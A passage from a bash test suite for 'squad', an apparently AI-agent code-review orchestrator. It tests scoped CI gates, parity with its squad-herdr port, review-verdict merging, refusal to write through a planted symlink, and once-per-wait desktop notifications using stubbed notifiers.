        "$GATE_DIR/$name.status" "squad-test-gate-scope-$name" \
        "$GATE_DIR/title.txt"
  ) >/dev/null 2>&1
  if [[ -f "$mark" ]]; then printf 'ran'; else printf 'skipped'; fi
}

check_eq "a composed gate stays out of a Ruby-only change" \
  "skipped" "$(run_scoped_gate rb_only js-ts "printf '# t\n' >> a.rb")"
check_eq "and records that as a skip, not a block" \
  "0" "$(cat "$GATE_DIR/rb_only.status")"
check_contains "and says which change it was not for" \
  "$(cat "$GATE_DIR/rb_only.result")" "no changed JS/TS file"
check_eq "a composed gate runs on a TypeScript change" \
  "ran" "$(run_scoped_gate ts_only js-ts "printf '// t\n' >> b.ts")"
# A deleted module is the change most likely to break a typecheck elsewhere, and
# it is the one a --diff-filter copied from run-rubocop would have dropped.
check_eq "a DELETED TypeScript file still runs a composed gate" \
  "ran" "$(run_scoped_gate ts_gone js-ts "git rm -q b.ts")"
check_eq "an untracked .tsx runs a composed gate" \
  "ran" "$(run_scoped_gate tsx_new js-ts "printf 'export const c = 2\n' > c.tsx")"
check_eq "a lockfile-only change runs a composed gate" \
  "ran" "$(run_scoped_gate lock_only js-ts "printf 'x\n' > pnpm-lock.yaml")"
check_eq "a docs-only change stays out of a composed gate" \
  "skipped" "$(run_scoped_gate docs_only js-ts "printf 'hi\n' > README.md")"
check_eq "a gate the project declared runs whatever changed" \
  "ran" "$(run_scoped_gate declared always "printf '# t\n' >> a.rb")"

# A run created before the scope existed has no scope file, and its gate was
# either an override or a ci:gates script. Both of those are always.
rm -f "$GATE_DIR/legacy.ran" "$GATE_DIR/legacy.scope"
printf "touch '%s'\n" "$GATE_DIR/legacy.ran" > "$GATE_DIR/legacy.txt"
(
  cd "$SCOPE_REPO" && git reset -q --hard HEAD && git clean -qfd &&
    printf '# t\n' >> a.rb &&
    "$GEN/run-extra-gate" "$GATE_DIR/legacy.txt" "$GATE_DIR/legacy.result" \
      "$GATE_DIR/legacy.status" "squad-test-gate-scope-legacy" \
      "$GATE_DIR/title.txt"
) >/dev/null 2>&1
check_eq "a run with no scope file behaves as always" \
  "0" "$([[ -f "$GATE_DIR/legacy.ran" ]]; echo $?)"

# A `test` script of bare `vitest` or `jest` is a WATCH, and a watching gate
# hangs until the wait timeout instead of failing. Both runners read CI as "run
# once", which is the only reason composing a project's `test` script is safe.
printf 'printf "CI=%%s\\n" "${CI:-unset}"\n' > "$GATE_DIR/ci.txt"
printf 'always\n' > "$GATE_DIR/ci.scope"
(
  cd "$GATE_DIR" &&
    "$GEN/run-extra-gate" "$GATE_DIR/ci.txt" "$GATE_DIR/ci.result" \
      "$GATE_DIR/ci.status" "squad-test-gate-scope-ci" "$GATE_DIR/title.txt"
) >/dev/null 2>&1
check_contains "the gate runs its command with CI set, so a watch cannot hang it" \
  "$(cat "$GATE_DIR/ci.result")" "CI=1"

echo ""

# =================================================================== squad-herdr ==
#
# squad-herdr carries a near-copy of this review flow and the two are meant not
# to diverge. These are the same invariants, checked against its own generated
# surface - deliberately thin, because squad-herdr's full behaviour is not this
# suite's subject.
echo "squad-herdr (the same four levers, ported)"

HERDR="$(dirname "$SQUAD")/squad-herdr"
if [[ ! -f "$HERDR" ]]; then
  no "squad-herdr exists next to squad" "not found: $HERDR"
else
  HGEN="$ROOT/gen-herdr"
  "$HERDR" gen-helpers "$HGEN" >/dev/null 2>&1
  check_eq "squad-herdr gen-helpers succeeds" "0" "$?"
  check_file "squad-herdr generates the correctness checklist" "$HGEN/checklist.correctness.md"
  check_file "squad-herdr generates the security checklist" "$HGEN/checklist.security.md"
  check_file "squad-herdr generates the diff classifier" "$HGEN/classify-diff"

  # Every classifier and delta assertion in this suite runs against SQUAD's
  # generated helper. squad-herdr keeps byte-identical copies of the three
  # shared helpers, and that is the only thing making those assertions speak for
  # it too - so a regression landing in one script and not the other is caught
  # here rather than silently going unreviewed on the herdr side.
  # classify-diff and write-lens-result left this list when squad gained the
  # confirmation round (a delta-round pass is re-read at full scope, and no
  # lens may be carried forward in that round); squad-herdr is frozen and does
  # not follow.
  for shared in capture-review-baseline; do
    if diff -q "$GEN/$shared" "$HGEN/$shared" >/dev/null 2>&1; then
      ok "squad and squad-herdr generate an identical $shared"
    else
      no "squad and squad-herdr generate an identical $shared" \
        "the two copies have diverged; the assertions above cover only squad's"
    fi
  done
  check_file "squad-herdr generates the lens-result writer" "$HGEN/write-lens-result"
  check_file "squad-herdr generates the extra gate helper" "$HGEN/run-extra-gate"

  HPROMPT="$(cat "$HGEN/manager-prompt.md")"
  check_contains "squad-herdr runs the extra gate before the review lenses" \
    "$HPROMPT" "After Brakeman and BEFORE the review lenses, ALWAYS run the extra gate helper"
  check_contains "squad-herdr requires status 0 from the extra gate" \
    "$HPROMPT" "Extra gate status must be 0."
  check_absent "squad-herdr no longer commands pasting the checklist" \
    "$HPROMPT" "Paste its contents"
  check_absent "squad-herdr no longer commands running both lenses every round" \
    "$HPROMPT" "ALWAYS run BOTH lenses"
  check_contains "squad-herdr keeps round 1 on the full diff" \
    "$HPROMPT" "Round 1 reviews the FULL uncommitted diff."
  check_contains "squad-herdr states the round-2+ delta rule" \
    "$HPROMPT" "Round 2 and later review only what"
  check_contains "squad-herdr falls back to full on any delta failure" \
    "$HPROMPT" "EVERY failure around the delta falls back to the FULL diff"
  check_contains "squad-herdr keeps the skip decision on the full change" \
    "$HPROMPT" "always computed on the FULL change, never on the"
  check_contains "squad-herdr states the skip rule sentence" "$HPROMPT" "$RULE"
  check_contains "squad-herdr states the carry-forward rule" \
    "$HPROMPT" "Carry-forward is the narrow exception,"
  check_contains "squad-herdr states lens independence as absolute" \
    "$HPROMPT" "LENS INDEPENDENCE IS ABSOLUTE"
  check_contains "squad-herdr states the round cap" \
    "$HPROMPT" "There is a HARD cap of 3 review rounds"
  # squad-herdr has no await-po helper - there is no tmux window name to badge -
  # so the cap tells the Manager to report to PO directly instead of marking.
  check_contains "squad-herdr reports to PO at the cap instead of marking" \
    "$HPROMPT" "Report the outstanding findings,"
  check_contains "squad-herdr references the per-lens checklist by path" \
    "$HPROMPT" "must name $HGEN/checklist.security.md as a file Advisor MUST"

  hmerged="$(sed -n 's/^- \[\([A-Z][A-Z0-9_-]*\)\].*/\1/p' "$HGEN/checklist.merged.md" | sort -u)"
  hcorrectness="$(sed -n 's/^- \[\([A-Z][A-Z0-9_-]*\)\].*/\1/p' "$HGEN/checklist.correctness.md")"
  hsecurity="$(sed -n 's/^- \[\([A-Z][A-Z0-9_-]*\)\].*/\1/p' "$HGEN/checklist.security.md")"
  hmissing=""
  for id in $hmerged; do
    if [[ "$hcorrectness" != *"$id"* && "$hsecurity" != *"$id"* ]]; then
      hmissing="$hmissing $id"
    fi
  done
  check_eq "squad-herdr loses no checklist ID in the split" "" "$hmissing"

  # squad-herdr keeps its OWN copy of merge-reviews - it is a documented port,
  # not a byte-identical file - so the status-forces-must_fix fix has to be
  # asserted against that copy separately.
  HM="$ROOT/herdr-merge"
  mkdir -p "$HM"
  fresh_pass "No issues found." > "$HM/c.json"; printf '2\n' > "$HM/c.status"
  fresh_pass "No issues found." > "$HM/s.json"; printf '0\n' > "$HM/s.status"
  "$HGEN/merge-reviews" "$HM/c.json" "$HM/c.status" "$HM/s.json" "$HM/s.status" \
    "$HM/out.json" "$HM/out.status" >/dev/null 2>&1
  check_eq "squad-herdr also refuses a pass for a failed lens" \
    "must_fix" "$(jq -r '.verdict' "$HM/out.json")"
  check_contains "squad-herdr names the failed lens too" \
    "$(jq -r '.must_fix | join("\n")' "$HM/out.json")" "[correctness] LENS RUN FAILED with status 2"

  # squad-herdr's merge-reviews is a separate port, so the pass-carrying-
  # must_fix fix has to be asserted against that copy too.
  printf '{"verdict":"pass","summary":"ok","must_fix":["[SEC-004] real issue"],"should_fix":[],"test_gaps":[]}\n' > "$HM/c.json"
  fresh_pass "No issues found." > "$HM/s.json"
  printf '0\n' > "$HM/c.status"; printf '0\n' > "$HM/s.status"
  "$HGEN/merge-reviews" "$HM/c.json" "$HM/c.status" "$HM/s.json" "$HM/s.status" \
    "$HM/inc.json" "$HM/inc.status" >/dev/null 2>&1
  check_ne "squad-herdr refuses a pass carrying must_fix findings" \
    "pass" "$(jq -r '.verdict' "$HM/inc.json")"
  check_ne "squad-herdr leaves a non-zero status for it" "0" "$(cat "$HM/inc.status")"

  HVICTIM="$ROOT/herdr-victim.txt"
  printf 'PRECIOUS\n' > "$HVICTIM"
  HHOSTILE="$ROOT/herdr-hostile"
  mkdir -p "$HHOSTILE"
  ln -s "$HVICTIM" "$HHOSTILE/run-coder"
  "$HERDR" gen-helpers "$HHOSTILE" >/dev/null 2>&1
  check_ne "squad-herdr refuses a directory with a pre-existing symlink" "0" "$?"
  check_eq "squad-herdr leaves the symlink target untouched" "PRECIOUS" "$(cat "$HVICTIM")"

  HBAD_OUT="$(SQUAD_REVIEW_MAX_ROUNDS=0 "$HERDR" gen-helpers "$ROOT/gen-herdr-bad" 2>&1)"
  check_eq "squad-herdr rejects a non-positive round cap" "1" "$?"
  check_contains "squad-herdr says why it rejected the round cap" \
    "$HBAD_OUT" "Error: SQUAD_REVIEW_MAX_ROUNDS must be a positive integer."
fi

echo ""

# ======================================================== await-po notifies ==
#
# The window-name badge only reaches a PO who is looking at tmux. The marker
# exists for the opposite case - the PO walked away because the squad was busy -
# so `mark` also posts a desktop notification. What has to be pinned here is the
# ONCE PER WAIT rule: mark is idempotent and the Manager may call it more than
# once inside a single wait, and a notification per call would train the PO to
# ignore them.
echo ""
echo "await-po (the desktop notification, once per wait)"

AP="$ROOT/awaitpo"
mkdir -p "$AP"
"$SQUAD" gen-helpers "$AP" >/dev/null 2>&1
check_file "gen-helpers writes the await-po helper" "$AP/await-po"

# BOTH notifiers are stubbed, each tagging the shared log with its own name.
#
# Stubbing only osascript made this suite environment-dependent and it passed
# for the wrong reason: the helper prefers terminal-notifier, so on a machine
# that has it - a GitHub macOS runner does - the osascript stub is correctly
# never reached and every count came back 0.
#
# PATH is also narrowed to the stub directory plus the system directories for
# these checks. That is what makes the FALLBACK case decidable: nothing named
# terminal-notifier can be found unless this suite put it there, because brew
# installs it outside /usr/bin and /bin.
export NOTIFY_STUB_LOG="$ROOT/notify.log"
: > "$NOTIFY_STUB_LOG"

make_notifier_stub() {
  local name="$1" rc="${2:-0}"
  cat > "$ROOT/bin/$name" <<STUB
#!/usr/bin/env bash
printf '$name %s\n' "\$*" >> "\$NOTIFY_STUB_LOG"
exit $rc
STUB
  chmod +x "$ROOT/bin/$name"
}

# tmux is reached through the stub in $ROOT/bin; everything else await-po uses
# (head, tr, sed, cut, date, mv, rm) lives in /usr/bin or /bin.
NOTIFY_PATH="$ROOT/bin:/usr/bin:/bin"
await_po() { PATH="$NOTIFY_PATH" "$AP/await-po" "$@"; }

notify_count() { grep -c . "$NOTIFY_STUB_LOG" 2>/dev/null || true; }
notify_count_of() { grep -c "^$1 " "$NOTIFY_STUB_LOG" 2>/dev/null || true; }

printf 'TEST | 通知のタイトル\n' > "$AP/title.txt"

# --- the preferred path, when terminal-notifier is installed ------------------
make_notifier_stub terminal-notifier
make_notifier_stub osascript
rm -f "$AP/awaiting-po.env"
await_po mark 'plan approval' >/dev/null 2>&1
check_eq "terminal-notifier is preferred when it is installed" "1" "$(notify_count_of terminal-notifier)"
check_eq "and osascript is not also called" "0" "$(notify_count_of osascript)"
check_contains "terminal-notifier is told to bring iTerm forward" \
  "$(cat "$NOTIFY_STUB_LOG")" 'com.googlecode.iterm2'

# --- the fallback path, on a machine without it ------------------------------
rm -f "$ROOT/bin/terminal-notifier"
make_notifier_stub osascript
: > "$NOTIFY_STUB_LOG"

rm -f "$AP/awaiting-po.env"
await_po mark 'plan approval' >/dev/null 2>&1
check_eq "the first mark notifies" "1" "$(notify_count)"
check_eq "and it falls back to osascript" "1" "$(notify_count_of osascript)"

await_po mark 'plan approval' >/dev/null 2>&1
check_eq "a re-mark inside the same wait does not notify again" "1" "$(notify_count)"

await_po clear >/dev/null 2>&1
check_eq "clear itself never notifies" "1" "$(notify_count)"

await_po mark 'review round cap reached' >/dev/null 2>&1
check_eq "the next wait notifies again" "2" "$(notify_count)"

check_contains "the notification carries the reason" \
  "$(cat "$NOTIFY_STUB_LOG")" 'review round cap reached'
check_contains "the notification carries the run title as the subtitle" \
  "$(cat "$NOTIFY_STUB_LOG")" 'TEST | 通知のタイトル'

# A notifier that fails must not fail the squad: the Manager would have to read
# the error, and the marker file - the durable truth - is already written.
make_notifier_stub osascript 3
await_po clear >/dev/null 2>&1
await_po mark 'notifier is broken' >/dev/null 2>&1
check_eq "a failing notifier still leaves mark successful" "0" "$?"
check_file "the marker is written even when the notification fails" "$AP/awaiting-po.env"

# A notifier that is missing ENTIRELY, which is every non-macOS machine.
rm -f "$ROOT/bin/osascript"
await_po clear >/dev/null 2>&1
await_po mark 'no notifier at all' >/dev/null 2>&1
check_eq "no notifier at all still leaves mark successful" "0" "$?"
check_file "the marker is written with no notifier present" "$AP/awaiting-po.env"

# A title.txt that does not exist yet (a run marking before the title lands).
make_notifier_stub osascript
: > "$NOTIFY_STUB_LOG"
rm -f "$AP/title.txt" "$AP/awaiting-po.env"
await_po mark 'no title yet' >/dev/null 2>&1
check_eq "a missing title.txt still leaves mark successful" "0" "$?"
check_contains "and the subtitle falls back to 'squad'" "$(cat "$NOTIFY_STUB_LOG")" 'squad'

rm -f "$ROOT/bin/osascript" "$ROOT/bin/terminal-notifier"

echo ""
check_absent "nothing in this suite ever killed a window" "$(cat "$TMUX_STUB_LOG")" "kill-window"
check_absent "nothing in this suite ever killed a session" "$(cat "$TMUX_STUB_LOG")" "kill-session"
check_absent "nothing in this suite ever killed a server" "$(cat "$TMUX_STUB_LOG")" "kill-server"

echo ""
printf 'passed %d, failed %d\n' "$PASS" "$FAIL"
[[ "$FAIL" -eq 0 ]]
